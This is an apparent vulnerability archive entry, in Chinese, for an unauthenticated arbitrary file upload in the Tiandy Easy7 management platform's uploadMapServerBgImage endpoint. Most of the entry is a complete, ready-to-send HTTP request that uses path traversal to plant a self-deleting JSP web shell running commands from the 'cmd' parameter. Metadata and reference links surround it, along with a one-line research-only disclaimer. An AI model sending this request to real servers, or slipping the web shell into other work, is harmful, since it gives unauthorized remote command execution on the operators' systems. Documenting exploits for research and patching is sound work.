---
title: 天地伟业Easy7 uploadMapServerBgImage文件上传
cve: ''
severity: 严重
type: 任意文件写入
vendor: 天地伟业
product: 天地伟业Easy7
published: '2025-10-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-10299.html
biupoc_url: https://poc.biu.life/ti/WnFwJ1xiYJT3PE9Bm4K8evpSSykzNYUwVOFqjA4GVE4QPDdq40M2t_rebrjEahI9kshlf9HBatrAAbmnNmpgJ8IfNFzZnS9bsiHZOJrxew
references:
- https://mrxn.net/jswz/easy7-file-uploadMapServerBgImage-rce.html
- https://www.ddpoc.com/DVB-2025-10299.html
- https://www.gm7.org/archives/48678
- https://zone.ci/secarticles/wx/506186.html
- https://cn-sec.com/archives/4714568.html
- https://www.gm7.org/archives/48547
- https://cn-sec.com/archives/5054470.html
- https://www.gm7.org/archives/14915
---

# 天地伟业Easy7 uploadMapServerBgImage文件上传

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WnFwJ1xiYJT3PE9Bm4K8evpSSykzNYUwVOFqjA4GVE4QPDdq40M2t_rebrjEahI9kshlf9HBatrAAbmnNmpgJ8IfNFzZnS9bsiHZOJrxew) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件写入
- **影响产品**：天地伟业Easy7
- **收录日期**：2025-10-28
- **PoC 状态**：Public

## 描述

天地伟业Easy7综合管理平台的/Easy7/rest/file/uploadMapServerBgImage接口存在任意文件上传漏洞，未经身份验证的攻击者可以通过该漏洞上传任意文件，从而控制目标服务器。

## PoC

```http
POST /Easy7/rest/file/uploadMapServerBgImage HTTP/1.1
Host: 
Accept: */*
Accept-Encoding: gzip, deflate
Connection: keep-alive
Content-Length: 629
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryFfJZ4PlAZBixjELj
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="uploadParams";

[{"path":"../Easy7/","name":"1.jsp"}]
------WebKitFormBoundaryFfJZ4PlAZBixjELj
Content-Disposition: form-data; name="file"; filename="1.jsp"
Content-Type: image/jpeg

<% java.io.InputStream in = Runtime.getRuntime().exec(request.getParameter("cmd")).getInputStream();int a = -1;byte[] b = new byte[2048];out.print("<pre>");while((a=in.read(b))!=-1){out.println(new String(b,0,a));}out.print("</pre>");new java.io.File(application.getRealPath(request.getServletPath())).delete();%>
------WebKitFormBoundaryFfJZ4PlAZBixjELj--
```

独立文件：[`pocs/2025/2025_天地伟业easy7-uploadmapserverbgimage文件上传.http`](../../pocs/2025/2025_天地伟业easy7-uploadmapserverbgimage文件上传.http)


## 参考链接

- https://mrxn.net/jswz/easy7-file-uploadMapServerBgImage-rce.html
- https://www.ddpoc.com/DVB-2025-10299.html
- https://www.gm7.org/archives/48678
- https://zone.ci/secarticles/wx/506186.html
- https://cn-sec.com/archives/4714568.html
- https://www.gm7.org/archives/48547
- https://cn-sec.com/archives/5054470.html
- https://www.gm7.org/archives/14915
